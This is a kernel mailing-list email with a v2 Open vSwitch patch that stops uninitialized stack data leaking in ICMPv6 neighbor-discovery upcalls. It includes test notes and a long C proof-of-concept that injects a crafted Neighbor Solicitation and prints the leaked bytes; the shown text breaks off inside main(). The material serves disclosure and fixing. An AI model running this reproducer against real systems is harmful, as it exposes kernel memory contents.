Authentication-Results: smtp.subspace.kernel.org; arc=none smtp.remote-ip=74.125.227.138
ARC-Seal: i=1; d=subspace.kernel.org; s=arc20261015; a=rsa-sha256; cv=none;
	t=1797852516;
	b=TtRy6Q70El7bkCOEbr9lwm511qYin/7Obw9gTbtNg9hjrxc3cUBKBmKQyDYUOQVymURE
	 DrfQxlCEi3FGcioXw64P9CFN/zA7ONo4UUkr5DSanflNRaeB6zfKxuBG4pmlN8wRTxd9K
	 hFEWTF8UPu8z6dm6FWBlfUQKY1+sfhLO4Kjx/Mar4B5swBtroMDCcZG8+RWypsG1z0ZGU
	 7c+Dzveu6rn6i4lNZoMVTJIxM9LACkL/n7giDgqMS/U+mwhJiMbl9y3m09dXqRKUri9B7
	 LllvlFXlp8//HVNFJhHAvHoaQQnmuC6nvbGHzbwu7ahVyi1EEqSrYI5zbKA54Ug8Glw==
ARC-Message-Signature: i=1; d=subspace.kernel.org; s=arc20261015;
	a=rsa-sha256; c=relaxed/relaxed; t=1797852516;
	h=DMARC-Filter:Received:DKIM-Signature:X-Google-DKIM-Signature:
	 X-Forwarded-Encrypted:X-Gm-Message-State:X-Gm-Gg:X-Received:Received:
	 From:To:Cc:Subject:Date:Message-Id:X-Mailer:MIME-Version:
	 Content-Transfer-Encoding;
	bh=3fdvy6WnEb9gwweKKdyxi9U5+kVmiiT6a+0DsjXEI5I=;
	b=EmkPKp8sDY6NO8zj2PcR4l9mN2Rp6gJVsxnvaCmfZ8986/w0DfdmJAPyA6elqWITDDZ0
	 hsKU6GffQ2lSeXiEySeTD7dXViLz5ci6TB5xhjGp5RzO8wpYqboXNkjfYw9JczuJ5DbOK
	 +oceLsOWqs0/TiCo88I3vwcHaYpoFet8HIS66H10tGVW7bkPE344gBX9M2x9O221kpY1e
	 QGQ5GnJ1Y94qYIK9JFUrF7fxE2gR6cjQFOI4JGD7YKIPOQw0Vmfc7gGJF4bY16t7J/4Os
	 E5LlmonOzw47T7ETEqztTzpp8yMfDR/RUE9Qy1pXJgbGOXIGTuXR62HoUeXKi61J6Lg==
ARC-Authentication-Results: i=1; smtp.subspace.kernel.org; 
	dmarc=pass header.from=gmail.com;
	spf=pass smtp.mailfrom=gmail.com;
	dkim=pass header.d=gmail.com header.i=@gmail.com header.a=rsa-sha256 header.s=20260707 header.b=XKKKkTow;
	arc=none smtp.remote-ip=74.125.227.138
Received: from mail-pj2-f10.google.com (mail-pj2-f10.google.com [74.125.227.138])
	(using TLSv1.3 with cipher TLS_AES_128_GCM_SHA256 (128/128 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id 6FA22606A337
	for <stable@vger.kernel.org>; Mon, 21 Dec 2026 11:28:35 +0000 (UTC)
DMARC-Filter: OpenDMARC Filter v1.4.2 smtp.subspace.kernel.org 6FA22606A337
Authentication-Results: smtp.subspace.kernel.org; dmarc=pass (p=none dis=none) header.from=gmail.com
Authentication-Results: smtp.subspace.kernel.org; spf=pass smtp.mailfrom=gmail.com
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key) header.d=gmail.com header.i=@gmail.com header.a=rsa-sha256 header.s=20260707 header.b=XKKKkTow
Received: by mail-pj2-f10.google.com with SMTP id 98e67ed59e1d1-3b50fdbb269so1208398a91.1
        for <stable@vger.kernel.org>; Mon, 21 Dec 2026 03:28:35 -0800 (PST)
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=gmail.com; s=20260707; t=1797852515; x=1798457315; darn=vger.kernel.org;
        h=content-transfer-encoding:mime-version:message-id:date:subject:cc
         :to:from:from:to:cc:subject:date:message-id:reply-to:content-type;
        bh=3fdvy6WnEb9gwweKKdyxi9U5+kVmiiT6a+0DsjXEI5I=;
        b=XKKKkTowy1I+pfXvdIKVevwe5yFSH2DDa2GIx5Qg3+DkWjbMb3DLPsosSfpdwGo8uJ
         4O6mfCnbxOA5fDx1G8KCNIU7KZVXEbql5FE1fzZU9rVR5yNs1//sMvSl0HgfgU3gyuPB
         x09DEgpnOjUMxakR9dZZaFIIQKZPfwMCEArp/aWV/lgY0OnaatcIFg2CFqJE+SUqcznA
         OI4IPyBkBWHeWhi2aYXLIaQEOKGyehOTtimDsHKy+FUOdqBhAZZEsFj1fUw+8WrS/WSe
         gvzStsM/kN8jbytUrkFrvD+QnL3QReEGU3oty27jgt92aF+3RA4Bh6a/RgJaaRuDv2gU
         NKOQ==
X-Google-DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=1e100.net; s=20260707; t=1797852515; x=1798457315;
        h=content-transfer-encoding:mime-version:message-id:date:subject:cc
         :to:from:x-gm-gg:x-gm-message-state:from:to:cc:subject:date
         :message-id:reply-to:content-type;
        bh=3fdvy6WnEb9gwweKKdyxi9U5+kVmiiT6a+0DsjXEI5I=;
        b=OYfvWi5QaXHPZd8GjCSKlfnmW2txwOBc91DGqpMNc/AVFlsU1frPZsvwtCviCoxs2S
         6MiBqwSG91tkfa1+26oBJq9XJU9UAwCY85NuIVYmQ3h72kbE9ouJoPS6VN7fY65N9k0L
         HL/DRBr/ihGFVzlbrwh7vCChhPphfNxFoAehCcc3oDJHoTwFk6lU6x+6TzYoUawWcONa
         /LC7NB3imlPg2mJn1mMfCTkqQGnl2VN0TvGmMnJQe3VuQCGYmqupC8kKZtzgBDuPJL+c
         EoQDvJ24wns45x1y6tJEJzwBdPQHABiSL+LFOShK3TtxpOOKDHQZJ8IRhqXCw6HsEzea
         33SQ==
X-Forwarded-Encrypted: i=1; AL+hErGjPxiz+DkV21XUtjv8dmqDb6sGCCyTOl/BDgpqjSZPHqiJWKPGsjx5PQmRTFEUfoq3m7mTjiE=@vger.kernel.org
X-Gm-Message-State: AB4q+uECkPJzfFMxcvSFzU01vpOc2dX+deriLnRHpU7/jM8YYIuISImi
	FUHl0DxTIbV/e92Sos406acePoWXACL33pcvuMphi/dL0iLd2at3ccJR
X-Gm-Gg: AZFdTZfXZb/aC5zoAzfEwLu64iwMocvMXZG8jwVpMF+YAnlt4HXg/0RmeMjcVjFJmpK
	S53sY5LR5mkWLxQ8nk0QaBiRpS1o0mNKT1BZV1OZaMqU7EvaTFDqalHq9b3FJ/F+FfPefycZWIU
	QdRiyp66veT24qrqfB5g/dCp07wdwv6a7zbey0ZtRGYlBswtqpM/YILoOxfjFYq8ZzzYVe0Hv81
	pCpqwwcCQ6qhS/0di0VYtBQTB4aUTjxcavFnTg1hDRfmBdl0sOh7gWQm+DF/oYq92YvlPJG9uri
	w2XYtdw6w46MwPKib8gNGG1XrY4N9axQjMsjMxI4ZCC8EZA0WmURDRkIju0lmCmBRnljRz8l2e0
	eDM2kTUjSLLw3OmC83zTR3dMIPGcuixOe5UE+Sjo3IhB7oBIi+c6zNCYKNy/KtA7xNwTvDSD034
	eeCVGhyDlbJUh2PQxoi8Wbv2urbB5RkH+FGuKMSX0JUlZoMRf4KQgr+Zf56yDUd++YGTYm4IKZg
	gIHLMWJ/NwCGxW3kEaxv8GArw6QIs6p2ltAmPgcofEbIzou0WAQJReNbz/41zPO1hQga9cVgEcl
	QMNQZDJWmzKXOMD+2gDdjg5rGVtoZW32zBDgfezZ3rbp9LX3lyy2N2HtCjY=
X-Received: by 2002:a17:90b:3c8d:b0:3b9:9e2b:7257 with SMTP id 98e67ed59e1d1-3b9b3a8bab6mr5553730a91.19.1797852514593;
        Mon, 21 Dec 2026 03:28:34 -0800 (PST)
Received: from amax.cluster.local ([115.233.223.43])
        by smtp.gmail.com with ESMTPSA id 98e67ed59e1d1-3bb7c841951sm5832592a91.14.2026.12.21.03.28.29
        (version=TLS1_3 cipher=TLS_AES_256_GCM_SHA384 bits=256/256);
        Mon, 21 Dec 2026 03:28:34 -0800 (PST)
From: l1za0.sec@gmail.com
To: aconole@redhat.com
Cc: echaudro@redhat.com,
	i.maximets@ovn.org,
	davem@davemloft.net,
	edumazet@kernel.org,
	kuba@kernel.org,
	pabeni@redhat.com,
	horms@kernel.org,
	netdev@vger.kernel.org,
	dev@openvswitch.org,
	linux-kernel@vger.kernel.org,
	Haocheng Yu <l1za0.sec@gmail.com>,
	Yihe Zhang <l1zao@zju.edu.cn>,
	stable@vger.kernel.org
Subject: [PATCH v2] net: openvswitch: only export ND data for zero ICMPv6 code
Date: Mon, 21 Dec 2026 19:28:17 +0800
Message-Id: <20261221112817.585657-1-l1za0.sec@gmail.com>
X-Mailer: git-send-email 2.30.2
X-Mailing-List: stable@vger.kernel.org
List-Id: <stable.vger.kernel.org>
List-Post: <mailto:stable@vger.kernel.org>
List-Help: <mailto:stable+help@vger.kernel.org>
List-Subscribe: <mailto:stable+subscribe@vger.kernel.org>
List-Unsubscribe: <mailto:stable+unsubscribe@vger.kernel.org>
List-Owner: <mailto:stable+owner@vger.kernel.org>
Precedence: list
MIME-Version: 1.0
Content-Transfer-Encoding: 8bit

From: Haocheng Yu <l1za0.sec@gmail.com>

The packet parser initializes the neighbor discovery fields only for
solicitation and advertisement messages with code zero. The netlink
serializer currently emits those fields based on the type alone, so an
upcall for a nonzero code can expose uninitialized key data.

Use the same neighbor discovery predicate as the parser when deciding
whether to emit the ND attribute.

Reported-by: Yihe Zhang <l1zao@zju.edu.cn>
Fixes: 7c988176b6c1 ("net: openvswitch: fix overwriting ct original tuple for ICMPv6")
Cc: stable@vger.kernel.org
Signed-off-by: Haocheng Yu <l1za0.sec@gmail.com>
---
v2:
- No code changes from v1. Add the runtime validation summary and the
  complete reproducer below.

Testing:
Validated on Linux 7.4.0-rc7 at commit
9e74372f2d5d53703018ea93805f0f3315399193 in a QEMU x86_64 guest with
CONFIG_OPENVSWITCH=y, CONFIG_INET6_AH disabled and CONFIG_INIT_STACK_NONE=y.
The boot log reported stack auto-initialization off. No sanitizer or
pattern-initialization build was used.

The reproducer creates an empty Open vSwitch datapath and internal vport,
injects a valid-checksum IPv6 Neighbor Solicitation with type 135 and
nonzero code 1, and decodes the resulting miss upcall. In five fresh boots
before the patch, every upcall reported ICMPv6 type 135/code 1 and contained
a 28-byte OVS_KEY_ATTR_ND attribute. Its target, source-link-layer and
target-link-layer fields contained nonzero stack data in every run (15 to 18
of the 28 bytes were nonzero), differing between boots and matching neither
the injected packet nor its link-layer addresses.

With this patch applied, the same frozen reproducer ran in ten fresh boots.
Every upcall still reported ICMPv6 type 135/code 1, but OVS_KEY_ATTR_ND was
absent in all ten runs. The reproducer below is complete and is not part of
the commit.

 net/openvswitch/flow_netlink.c | 3 +--
 1 file changed, 1 insertion(+), 2 deletions(-)

diff --git a/net/openvswitch/flow_netlink.c b/net/openvswitch/flow_netlink.c
index de0053f..783dbe4 100644
--- a/net/openvswitch/flow_netlink.c
+++ b/net/openvswitch/flow_netlink.c
@@ -2207,8 +2207,7 @@ static int __ovs_nla_put_key(const struct sw_flow_key *swkey,
 			icmpv6_key->icmpv6_type = ntohs(output->tp.src);
 			icmpv6_key->icmpv6_code = ntohs(output->tp.dst);
 
-			if (swkey->tp.src == htons(NDISC_NEIGHBOUR_SOLICITATION) ||
-			    swkey->tp.src == htons(NDISC_NEIGHBOUR_ADVERTISEMENT)) {
+			if (sw_flow_key_is_nd(swkey)) {
 				struct ovs_key_nd *nd_key;
 
 				nla = nla_reserve(skb, OVS_KEY_ATTR_ND, sizeof(*nd_key));
base-commit: 9e74372f2d5d53703018ea93805f0f3315399193
-- 
2.51.0

Reproducer (poc.c, complete and not part of the commit):

/*
 * Open vSwitch neighbor-discovery upcall reproducer.
 *
 * Runs as the static init process of a disposable QEMU guest.  It creates an
 * empty Open vSwitch datapath and an internal vport, injects one IPv6 Neighbor
 * Solicitation whose ICMPv6 code is nonzero, and decodes the resulting miss
 * upcall.  The decoded OVS_KEY_ATTR_ND payload is printed byte for byte.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/genetlink.h>
#include <linux/if.h>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <linux/netlink.h>
#include <linux/openvswitch.h>
#include <poll.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mount.h>
#include <sys/reboot.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>

#ifndef NLA_ALIGNTO
#define NLA_ALIGNTO 4
#endif
#ifndef NLA_ALIGN
#define NLA_ALIGN(length) (((length) + NLA_ALIGNTO - 1) & ~(NLA_ALIGNTO - 1))
#endif
#ifndef NLA_HDRLEN
#define NLA_HDRLEN ((int)NLA_ALIGN(sizeof(struct nlattr)))
#endif
#ifndef NLA_TYPE_MASK
#define NLA_TYPE_MASK 0x3fff
#endif

#define DATAPATH_NAME "ovsprobe0"
#define VPORT_NAME "probe0"
#define ND_PAYLOAD_LEN 28

static void say(const char *format, ...)
{
	char buffer[2048];
	va_list args;
	int length;

	va_start(args, format);
	length = vsnprintf(buffer, sizeof(buffer), format, args);
	va_end(args);
	if (length < 0)
		return;
	if ((size_t)length >= sizeof(buffer))
		length = sizeof(buffer) - 1;
	(void)write(STDOUT_FILENO, buffer, (size_t)length);
}

static void mount_filesystem(const char *source, const char *target,
			     const char *type)
{
	int result;

	(void)mkdir(target, 0755);
	errno = 0;
	result = mount(source, target, type, 0, NULL);
	say("POC_MOUNT type=%s rc=%d errno=%d\n",
	    type, result, result < 0 ? errno : 0);
}

static uint32_t next_sequence = 1;

static int netlink_send(int fd, struct nlmsghdr *nlh)
{
	struct sockaddr_nl kernel = { .nl_family = AF_NETLINK };
	ssize_t result;

	nlh->nlmsg_seq = next_sequence++;
	nlh->nlmsg_pid = 0;
	result = sendto(fd, nlh, nlh->nlmsg_len, 0,
			(struct sockaddr *)&kernel, sizeof(kernel));
	if (result < 0)
		return -errno;
	if ((size_t)result != nlh->nlmsg_len)
		return -EIO;
	return 0;
}

static int add_attr(struct nlmsghdr *nlh, size_t capacity, uint16_t type,
		    const void *data, size_t data_len)
{
	size_t offset = NLMSG_ALIGN(nlh->nlmsg_len);
	size_t length = NLA_HDRLEN + data_len;
	size_t padded = NLA_ALIGN(length);
	struct nlattr *attribute;

	if (offset + padded > capacity)
		return -ENOSPC;
	attribute = (struct nlattr *)((char *)nlh + offset);
	attribute->nla_type = type;
	attribute->nla_len = (uint16_t)length;
	memcpy((char *)attribute + NLA_HDRLEN, data, data_len);
	if (padded > length)
		memset((char *)attribute + length, 0, padded - length);
	nlh->nlmsg_len = (uint32_t)(offset + padded);
	return 0;
}

static void init_ovs_message(struct nlmsghdr *nlh, size_t capacity,
			     uint16_t family, uint16_t flags, uint8_t command,
			     uint8_t version, int dp_ifindex)
{
	struct genlmsghdr *genl;
	struct ovs_header *header;

	memset(nlh, 0, capacity);
	nlh->nlmsg_len = NLMSG_LENGTH(GENL_HDRLEN + sizeof(struct ovs_header));
	nlh->nlmsg_type = family;
	nlh->nlmsg_flags = flags;
	genl = (struct genlmsghdr *)NLMSG_DATA(nlh);
	genl->cmd = command;
	genl->version = version;
	header = (struct ovs_header *)((char *)genl + GENL_HDRLEN);
	header->dp_ifindex = dp_ifindex;
}

static int receive_ack(int fd, uint32_t sequence)
{
	char buffer[16384];

	for (;;) {
		ssize_t length = recv(fd, buffer, sizeof(buffer), 0);
		struct nlmsghdr *nlh;
		int remaining;

		if (length < 0) {
			if (errno == EINTR)
				continue;
			return -errno;
		}
		remaining = (int)length;
		for (nlh = (struct nlmsghdr *)buffer; NLMSG_OK(nlh, remaining);
		     nlh = NLMSG_NEXT(nlh, remaining)) {
			if (nlh->nlmsg_seq != sequence)
				continue;
			if (nlh->nlmsg_type == NLMSG_ERROR) {
				struct nlmsgerr *error = NLMSG_DATA(nlh);

				return error->error;
			}
		}
	}
}

static int resolve_family(int fd, const char *name, uint16_t *family_id)
{
	char request[512];
	char response[16384];
	struct nlmsghdr *nlh = (struct nlmsghdr *)request;
	struct genlmsghdr *genl;
	uint32_t sequence;
	int result;

	memset(request, 0, sizeof(request));
	nlh->nlmsg_len = NLMSG_LENGTH(GENL_HDRLEN);
	nlh->nlmsg_type = GENL_ID_CTRL;
	nlh->nlmsg_flags = NLM_F_REQUEST;
	genl = (struct genlmsghdr *)NLMSG_DATA(nlh);
	genl->cmd = CTRL_CMD_GETFAMILY;
	genl->version = 1;
	result = add_attr(nlh, sizeof(request), CTRL_ATTR_FAMILY_NAME,
			  name, strlen(name) + 1);
	if (result < 0)
		return result;
	result = netlink_send(fd, nlh);
	if (result < 0)
		return result;
	sequence = nlh->nlmsg_seq;

	for (;;) {
		ssize_t length = recv(fd, response, sizeof(response), 0);
		struct nlmsghdr *reply;
		int remaining;

		if (length < 0) {
			if (errno == EINTR)
				continue;
			return -errno;
		}
		remaining = (int)length;
		for (reply = (struct nlmsghdr *)response;
		     NLMSG_OK(reply, remaining);
		     reply = NLMSG_NEXT(reply, remaining)) {
			struct genlmsghdr *reply_genl;
			struct nlattr *attribute;
			int attributes_len;

			if (reply->nlmsg_seq != sequence)
				continue;
			if (reply->nlmsg_type == NLMSG_ERROR) {
				struct nlmsgerr *error = NLMSG_DATA(reply);

				return error->error ? error->error : -ENOENT;
			}
			reply_genl = (struct genlmsghdr *)NLMSG_DATA(reply);
			attributes_len = reply->nlmsg_len - NLMSG_HDRLEN -
					 GENL_HDRLEN;
			attribute = (struct nlattr *)((char *)reply_genl +
						     GENL_HDRLEN);
			for (; attributes_len >= (int)sizeof(*attribute) &&
			       attribute->nla_len >= NLA_HDRLEN &&
			       attribute->nla_len <= attributes_len;
			     attributes_len -= NLA_ALIGN(attribute->nla_len),
			     attribute = (struct nlattr *)((char *)attribute +
							   NLA_ALIGN(attribute->nla_len))) {
				if ((attribute->nla_type & NLA_TYPE_MASK) ==
				    CTRL_ATTR_FAMILY_ID &&
				    attribute->nla_len >= NLA_HDRLEN + sizeof(uint16_t)) {
					memcpy(family_id,
					       (char *)attribute + NLA_HDRLEN,
					       sizeof(*family_id));
					return 0;
				}
			}
			return -ENOENT;
		}
	}
}

static int create_datapath(int fd, uint16_t family, uint32_t upcall_port)
{
	char request[512];
	struct nlmsghdr *nlh = (struct nlmsghdr *)request;
	uint32_t features = 0;
	int result;

	init_ovs_message(nlh, sizeof(request), family,
			 NLM_F_REQUEST | NLM_F_ACK, OVS_DP_CMD_NEW,
			 OVS_DATAPATH_VERSION, 0);
	result = add_attr(nlh, sizeof(request), OVS_DP_ATTR_NAME,
			  DATAPATH_NAME, strlen(DATAPATH_NAME) + 1);
	if (!result)
		result = add_attr(nlh, sizeof(request), OVS_DP_ATTR_UPCALL_PID,
				  &upcall_port, sizeof(upcall_port));
	if (!result)
		result = add_attr(nlh, sizeof(request),
				  OVS_DP_ATTR_USER_FEATURES,
				  &features, sizeof(features));
	if (result)
		return result;
	result = netlink_send(fd, nlh);
	if (result)
		return result;
	return receive_ack(fd, nlh->nlmsg_seq);
}

static int create_vport(int fd, uint16_t family, int dp_ifindex,
			uint32_t upcall_port)
{
	char request[512];
	struct nlmsghdr *nlh = (struct nlmsghdr *)request;
	uint32_t type = OVS_VPORT_TYPE_INTERNAL;
	int result;

	init_ovs_message(nlh, sizeof(request), family,
			 NLM_F_REQUEST | NLM_F_ACK, OVS_VPORT_CMD_NEW,
			 OVS_VPORT_VERSION, dp_ifindex);
	result = add_attr(nlh, sizeof(request), OVS_VPORT_ATTR_NAME,
			  VPORT_NAME, strlen(VPORT_NAME) + 1);
	if (!result)
		result = add_attr(nlh, sizeof(request), OVS_VPORT_ATTR_TYPE,
				  &type, sizeof(type));
	if (!result)
		result = add_attr(nlh, sizeof(request),
				  OVS_VPORT_ATTR_UPCALL_PID,
				  &upcall_port, sizeof(upcall_port));
	if (result)
		return result;
	result = netlink_send(fd, nlh);
	if (result)
		return result;
	return receive_ack(fd, nlh->nlmsg_seq);
}

static int interface_index(const char *name)
{
	struct ifreq ifr;
	int fd;

	fd = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	memset(&ifr, 0, sizeof(ifr));
	strncpy(ifr.ifr_name, name, IFNAMSIZ - 1);
	if (ioctl(fd, SIOCGIFINDEX, &ifr) < 0) {
		int saved = errno;

		close(fd);
		return -saved;
	}
	close(fd);
	return ifr.ifr_ifindex;
}

static int interface_up(const char *name)
{
	struct ifreq ifr;
	int fd;
	int result;

	fd = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	memset(&ifr, 0, sizeof(ifr));
	strncpy(ifr.ifr_name, name, IFNAMSIZ - 1);
	result = ioctl(fd, SIOCGIFFLAGS, &ifr);
	if (!result) {
		ifr.ifr_flags |= IFF_UP;
		result = ioctl(fd, SIOCSIFFLAGS, &ifr);
	}
	result = result < 0 ? -errno : 0;
	close(fd);
	return result;
}

static uint32_t checksum_partial(const unsigned char *data, size_t length)
{
	uint32_t sum = 0;
	size_t index;

	for (index = 0; index + 1 < length; index += 2)
		sum += ((uint32_t)data[index] << 8) | data[index + 1];
	if (length & 1)
		sum += (uint32_t)data[length - 1] << 8;
	return sum;
}

static size_t build_neighbor_solicitation(unsigned char *frame,
					  size_t capacity)
{
	const unsigned char destination_mac[6] =
		{ 0x02, 0x00, 0x00, 0x00, 0x00, 0x02 };
	const unsigned char source_mac[6] =
		{ 0x02, 0x00, 0x00, 0x00, 0x00, 0x01 };
	const size_t ethernet_length = 14;
	const size_t ipv6_length = 40;
	const size_t icmp_length = 24;
	const size_t total = ethernet_length + ipv6_length + icmp_length;
	unsigned char *ipv6 = frame + ethernet_length;
	unsigned char *icmp = ipv6 + ipv6_length;
	struct in6_addr source_address;
	struct in6_addr target_address;
	uint32_t version_flow;
	uint16_t payload_length;
	uint32_t checksum;
	size_t index;

	if (total > capacity)
		return 0;
	memset(frame, 0, total);
	memcpy(frame, destination_mac, 6);
	memcpy(frame + 6, source_mac, 6);
	frame[12] = 0x86;
	frame[13] = 0xdd;

	version_flow = htonl(0x60000000U);
	payload_length = htons((uint16_t)icmp_length);
	memcpy(ipv6, &version_flow, 4);
	memcpy(ipv6 + 4, &payload_length, 2);
	ipv6[6] = 58;  /* NEXTHDR_ICMP */
	ipv6[7] = 255;
	(void)inet_pton(AF_INET6, "fd00::1", &source_address);
	(void)inet_pton(AF_INET6, "fd00::2", &target_address);
	memcpy(ipv6 + 8, &source_address, 16);
	memcpy(ipv6 + 24, &target_address, 16);

	icmp[0] = 135; /* NDISC_NEIGHBOUR_SOLICITATION */
	icmp[1] = 1;   /* Deliberately nonzero code, outside initialized case. */
	memcpy(icmp + 8, &target_address, 16);

	checksum = checksum_partial((unsigned char *)&source_address, 16) +
		   checksum_partial((unsigned char *)&target_address, 16) +
		   (uint32_t)(icmp_length >> 16) +
		   (uint32_t)(icmp_length & 0xffff) + 58;
	checksum += checksum_partial(icmp, icmp_length);
	while (checksum >> 16)
		checksum = (checksum & 0xffff) + (checksum >> 16);
	checksum = ~checksum & 0xffff;
	icmp[2] = (unsigned char)(checksum >> 8);
	icmp[3] = (unsigned char)(checksum & 0xff);
	for (index = 0; index < total; index++)
		say("%02x", frame[index]);
	say("\n");
	return total;
}

static void print_hex(const unsigned char *data, size_t length)
{
	size_t index;

	for (index = 0; index < length; index++)
		say("%02x", data[index]);
}

static int inspect_upcall(int fd, uint16_t packet_family)
{
	unsigned char buffer[65536];
	struct timespec start;

	(void)clock_gettime(CLOCK_MONOTONIC, &start);
	for (;;) {
		struct timespec now;
		struct pollfd descriptor = { .fd = fd, .events = POLLIN };
		ssize_t length;
		struct nlmsghdr *nlh;
		int remaining;
		int poll_result = poll(&descriptor, 1, 5000);

		if (poll_result == 0) {
			say("POC_UPCALL_TIMEOUT\n");
			return -ETIMEDOUT;
		}
		if (poll_result < 0) {
			if (errno == EINTR)
				continue;
			return -errno;
		}
		length = recv(fd, buffer, sizeof(buffer), 0);
		if (length < 0)
			return -errno;
		(void)clock_gettime(CLOCK_MONOTONIC, &now);
		say("POC_UPCALL_RECV bytes=%zd elapsed_ms=%lld\n",
		    length,
		    (long long)(now.tv_sec - start.tv_sec) * 1000 +
		    (now.tv_nsec - start.tv_nsec) / 1000000);
		remaining = (int)length;
		for (nlh = (struct nlmsghdr *)buffer;
		     NLMSG_OK(nlh, remaining);
		     nlh = NLMSG_NEXT(nlh, remaining)) {
			struct genlmsghdr *genl;
			struct nlattr *attribute;
			int attributes_len;
			int saw_nd = 0;
			int saw_target_packet = 0;

			if (nlh->nlmsg_type != packet_family)
				continue;
			genl = (struct genlmsghdr *)NLMSG_DATA(nlh);
			say("POC_UPCALL cmd=%u version=%u\n",
			    genl->cmd, genl->version);
			if (genl->cmd != OVS_PACKET_CMD_MISS)
				continue;
			attributes_len = nlh->nlmsg_len - NLMSG_HDRLEN -
					 GENL_HDRLEN - sizeof(struct ovs_header);
			attribute = (struct nlattr *)((char *)genl + GENL_HDRLEN +
						     sizeof(struct ovs_header));
			for (; attributes_len >= (int)sizeof(*attribute) &&
			       attribute->nla_len >= NLA_HDRLEN &&
			       attribute->nla_len <= attributes_len;
			     attributes_len -= NLA_ALIGN(attribute->nla_len),
			     attribute = (struct nlattr *)((char *)attribute +
							   NLA_ALIGN(attribute->nla_len))) {
				uint16_t type = attribute->nla_type & NLA_TYPE_MASK;

				say("POC_PACKET_ATTR type=%u len=%u\n",
				    type, attribute->nla_len);
				if (type != OVS_PACKET_ATTR_KEY)
					continue;
				{
					unsigned char *nested =
						(unsigned char *)attribute + NLA_HDRLEN;
					int nested_len = attribute->nla_len - NLA_HDRLEN;
					struct nlattr *key_attr =
						(struct nlattr *)nested;

					for (; nested_len >= (int)sizeof(*key_attr) &&
					       key_attr->nla_len >= NLA_HDRLEN &&
					       key_attr->nla_len <= nested_len;
					     nested_len -= NLA_ALIGN(key_attr->nla_len),
					     key_attr = (struct nlattr *)((char *)key_attr +
									   NLA_ALIGN(key_attr->nla_len))) {
						uint16_t key_type =
							key_attr->nla_type & NLA_TYPE_MASK;
						size_t key_length =
							key_attr->nla_len - NLA_HDRLEN;
						unsigned char *key_data =
							(unsigned char *)key_attr + NLA_HDRLEN;

						say("POC_KEY_ATTR type=%u len=%zu\n",
						    key_type, key_length);
						if (key_type == OVS_KEY_ATTR_ND) {
							size_t index;
							int nonzero = 0;

							say("POC_ND_ATTR len=%zu hex=",
							    key_length);
							print_hex(key_data, key_length);
							say("\n");
							for (index = 0; index < key_length; index++)
								if (key_data[index])
									nonzero++;
							say("POC_ND_NONZERO=%d\n", nonzero);
							saw_nd = 1;
						} else if (key_type == OVS_KEY_ATTR_ICMPV6 &&
							   key_length >= 2) {
							say("POC_ICMPV6 type=%u code=%u\n",
							    key_data[0], key_data[1]);
							if (key_data[0] == 135 && key_data[1] == 1)
								saw_target_packet = 1;
						} else if (key_type == OVS_KEY_ATTR_IN_PORT &&
							   key_length >= 4) {
							uint32_t in_port;

							memcpy(&in_port, key_data, 4);
							say("POC_IN_PORT=%u\n", in_port);
						}
					}
				}
			}
			if (!saw_target_packet) {
				say("POC_UPCALL_SKIP unrelated_packet=1\n");
				continue;
			}
			if (saw_nd)
				say("POC_RESULT=ND_ATTR_PRESENT\n");
			else
				say("POC_RESULT=ND_ATTR_ABSENT\n");
			return saw_nd ? 1 : 0;
		}
	}
}

static void power_off(void)
{
	sync();
	(void)reboot(RB_POWER_OFF);
	for (;;)
		pause();
}

int main(void)
{
	struct sockaddr_nl local = { .nl_family = AF_NETLINK };
	socklen_t local_length = sizeof(local);
	unsigned char frame[256];
	struct sockaddr_ll packet_address;
	uint16_t datapath_family, vport_family, packet_family;
	uint32_t upcall_port;
	size_t frame_length;
	int netlink_fd, packet_fd, packet_index;
	int dp_index, result;
	ssize_t sent;
	int sysctl_fd;

	setvbuf(stdout, NULL, _IONBF, 0);
	say("POC_BEGIN reproducer=ovs-nd-upcall\n");
	mount_filesystem("proc", "/proc", "proc");
	mount_filesystem("sysfs", "/sys", "sysfs");
	sysctl_fd = open("/proc/sys/net/ipv6/conf/all/disable_ipv6",
			 O_WRONLY | O_CLOEXEC);
	if (sysctl_fd >= 0) {
		sent = write(sysctl_fd, "1\n", 2);
		say("POC_DISABLE_AUTO_IPV6 rc=%zd errno=%d\n",
		    sent, sent < 0 ? errno : 0);
		close(sysctl_fd);
	} else {
		say("POC_DISABLE_AUTO_IPV6 open_errno=%d\n", errno);
	}

	netlink_fd = socket(AF_NETLINK, SOCK_RAW | SOCK_CLOEXEC, NETLINK_GENERIC);
	if (netlink_fd < 0) {
		say("POC_SOCKET_FAILED errno=%d\n", errno);
		goto out;
	}
	if (bind(netlink_fd, (struct sockaddr *)&local, sizeof(local)) < 0) {
		say("POC_BIND_FAILED errno=%d\n", errno);
		goto out;
	}
	if (getsockname(netlink_fd, (struct sockaddr *)&local, &local_length) < 0) {
		say("POC_GETSOCKNAME_FAILED errno=%d\n", errno);
		goto out;
	}
	upcall_port = local.nl_pid;
	say("POC_NETLINK_PORT=%u\n", upcall_port);

	result = resolve_family(netlink_fd, OVS_DATAPATH_FAMILY, &datapath_family);
	say("POC_RESOLVE name=%s rc=%d id=%u\n", OVS_DATAPATH_FAMILY,
	    result, result ? 0 : datapath_family);
	if (result)
		goto out;
	result = resolve_family(netlink_fd, OVS_VPORT_FAMILY, &vport_family);
	say("POC_RESOLVE name=%s rc=%d id=%u\n", OVS_VPORT_FAMILY,
	    result, result ? 0 : vport_family);
	if (result)
		goto out;
	result = resolve_family(netlink_fd, OVS_PACKET_FAMILY, &packet_family);
	say("POC_RESOLVE name=%s rc=%d id=%u\n", OVS_PACKET_FAMILY,
	    result, result ? 0 : packet_family);
	if (result)
		goto out;

